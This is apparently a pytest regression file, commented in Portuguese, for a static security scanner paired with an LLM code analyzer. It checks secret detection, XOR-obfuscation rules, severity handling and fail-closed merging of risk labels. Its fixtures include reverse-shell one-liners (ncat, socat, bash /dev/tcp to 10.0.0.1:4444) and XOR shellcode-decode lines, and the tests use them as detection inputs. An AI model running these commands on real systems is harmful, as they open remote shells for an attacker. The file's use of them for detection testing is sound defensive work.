"""Regressão dos fixes da revisão adversarial da camada Cisco (Sprint 43).

A verificação adversarial do workflow encontrou 3 problemas ALTA + 2 MEDIA +
lacunas de cobertura na camada determinística recém-criada. Estes testes travam
cada correção:

  #1 FAIL-OPEN  — success=True com data não-dict descartava achados CRITICAL.
  #2 \\b cego   — OPENAI_API_KEY/DB_PASSWORD/GITHUB_TOKEN não eram detectados.
  #3 rebaixar   — rótulo do LLM em inglês ('High') virava 'Médio' com finding MEDIUM.
  #4 XOR FP     — `crc ^ 0xFF` legítimo disparava OBFUSCATION.
  #5 robustez   — severidade fora do enum quebrava _pior_severidade.
  #7 cobertura  — reverse shells ncat/socat/dup2.

Nome 'test_sprint43_*' entra na allowlist do pre-commit de segredos do projeto.
"""
from __future__ import annotations

import pytest

from backend import llm_analyzer as A
from backend import security_merge as M
from backend import security_rules as R
from backend.security_taxonomy import Severity


def _regras(res: dict) -> set:
    return {f.get("regra") for f in res.get("findings", [])}


# =========================================================
# Fix #2 — segredos com prefixo underscore (\b inicial removido)
# =========================================================
# Valores alfanuméricos puros: sem espaço/aspas e SEM nenhum marcador de
# placeholder (your-/example/sample/dummy/fake/...), que suprimiria o achado.
@pytest.mark.parametrize("linha", [
    'OPENAI_API_KEY = "a1b2c3d4e5f6g7h8i9j0"',
    'DB_PASSWORD = "9z8y7x6w5v4u3t2s"',
    'AWS_SECRET_ACCESS_KEY = "k3jh2g1f0d9s8a7p6o5i"',
    'GITHUB_TOKEN = "qwe123rty456uio789z"',
    'MY_SECRET = "m9n8b7v6c5x4z3w2"',
])
def test_fix2_secret_assign_detecta_prefixo_underscore(linha):
    assert "GENERIC_SECRET_ASSIGN" in _regras(R.scan_content(linha, filename="config.py"))


def test_fix2_valor_nao_literal_nao_dispara():
    # Sem string literal após '=', não é segredo embutido (vem de env/função).
    res = R.scan_content('api_key = os.environ["X"]', filename="c.py")
    assert "GENERIC_SECRET_ASSIGN" not in _regras(res)


# =========================================================
# Fix #4 — XOR só com contexto de ofuscação (sem FP em bitwise)
# =========================================================
@pytest.mark.parametrize("linha", [
    "crc = crc ^ 0xFF",
    "mask = val ^ 0x80",
    "h = h ^ 0x1234567",
])
def test_fix4_xor_bitwise_legitimo_nao_dispara(linha):
    assert "XOR_DECODE" not in _regras(R.scan_content(linha, filename="util.py"))


@pytest.mark.parametrize("linha", [
    "data = bytes(b ^ 0x42 for b in shellcode)",
    "# xor decode payload aqui",
    "plain = [c ^ 0x13 for c in encrypted_payload]",
])
def test_fix4_xor_com_contexto_payload_dispara(linha):
    assert "XOR_DECODE" in _regras(R.scan_content(linha, filename="mal.py"))


# =========================================================
# Fix #7 — reverse shells ncat/socat/dup2
# =========================================================
@pytest.mark.parametrize("linha", [
    "ncat 10.0.0.1 4444 --exec /bin/bash",
    "socat TCP:10.0.0.1:4444 EXEC:/bin/sh",
    "os.dup2(s.fileno(), 0)",
])
def test_fix7_reverse_shell_variantes(linha):
    assert "REVERSE_SHELL" in _regras(R.scan_content(linha, filename="x.py"))


# =========================================================
# Fix #5 — _pior_severidade tolerante a severidade inválida
# =========================================================
def test_fix5_severidade_invalida_nao_quebra():
    assert R._pior_severidade([{"severidade": "SUPER_CRITICAL"}]) == Severity.INFO.value


def test_fix5_severidade_invalida_misturada_usa_a_valida():
    findings = [{"severidade": Severity.CRITICAL.value}, {"severidade": "BOGUS"}]
    assert R._pior_severidade(findings) == Severity.CRITICAL.value


# =========================================================
# Fix #3 — merge não rebaixa rótulo do LLM em inglês
# =========================================================
def _findings_medium() -> list[dict]:
    """Produz um conjunto de findings cujo PIOR é MEDIUM (HEX_BLOB), sem HIGH/CRITICAL."""
    texto = "buf = b'" + ("\\x41" * 25) + "'"
    findings = R.scan_content(texto, filename="m.py")["findings"]
    assert findings, "esperava ao menos um finding (HEX_BLOB)"
    assert M._rank_dos_findings(findings) == 2, "esperava MEDIUM como pior severidade"
    return findings


def test_fix3_high_ingles_com_finding_medium_nao_rebaixa():
    data = {"seguro": "Sim", "nivel_risco": "High", "observacoes_seguranca": ""}
    out = M.merge_security_findings(data, _findings_medium())
    assert M._rank_do_rotulo(out["nivel_risco"]) >= 3   # não virou 'Médio'


def test_fix3_critical_ingles_preservado():
    data = {"seguro": "Não", "nivel_risco": "Critical", "observacoes_seguranca": ""}
    out = M.merge_security_findings(data, _findings_medium())
    assert M._rank_do_rotulo(out["nivel_risco"]) >= 4


def test_fix3_rotulo_desconhecido_nao_rebaixa_com_medium():
    data = {"seguro": "Sim", "nivel_risco": "Severe", "observacoes_seguranca": ""}
    out = M.merge_security_findings(data, _findings_medium())
    assert out["nivel_risco"] == "Severe"  # desconhecido + MEDIUM => não toca o rótulo


# =========================================================
# Fix #1 — FAIL-OPEN fechado (success=True com data não-dict)
# =========================================================
def _findings_critical() -> list[dict]:
    findings = R.scan_content("bash -i >& /dev/tcp/10.0.0.1/4444")["findings"]
    assert any(f["regra"] == "REVERSE_SHELL" for f in findings)
    return findings


def test_fix1_success_true_data_none_com_critical_vira_fail_closed():
    res = A._aplicar_seguranca_deterministica(
        {"success": True, "data": None}, _findings_critical(), "repo-x")
    assert isinstance(res["data"], dict)
    assert res["data"]["seguro"] == "Não"
    assert res.get("deterministic_only") is True


@pytest.mark.parametrize("data_ruim", [None, [], "texto solto", 42])
def test_fix1_varias_formas_nao_dict_com_critical(data_ruim):
    res = A._aplicar_seguranca_deterministica(
        {"success": True, "data": data_ruim}, _findings_critical(), "r")
    assert isinstance(res["data"], dict) and res["data"]["seguro"] == "Não"


def test_fix1_erro_do_llm_com_critical_continua_fail_closed():
    res = A._aplicar_seguranca_deterministica(
        {"success": False, "error": "timeout"}, _findings_critical(), "r")
    assert res["success"] is True and res["data"]["seguro"] == "Não"


def test_fix1_success_true_data_none_sem_high_critical_nao_altera():
    res = A._aplicar_seguranca_deterministica(
        {"success": True, "data": None}, [], "r")
    assert res["data"] is None
    assert "deterministic_only" not in res
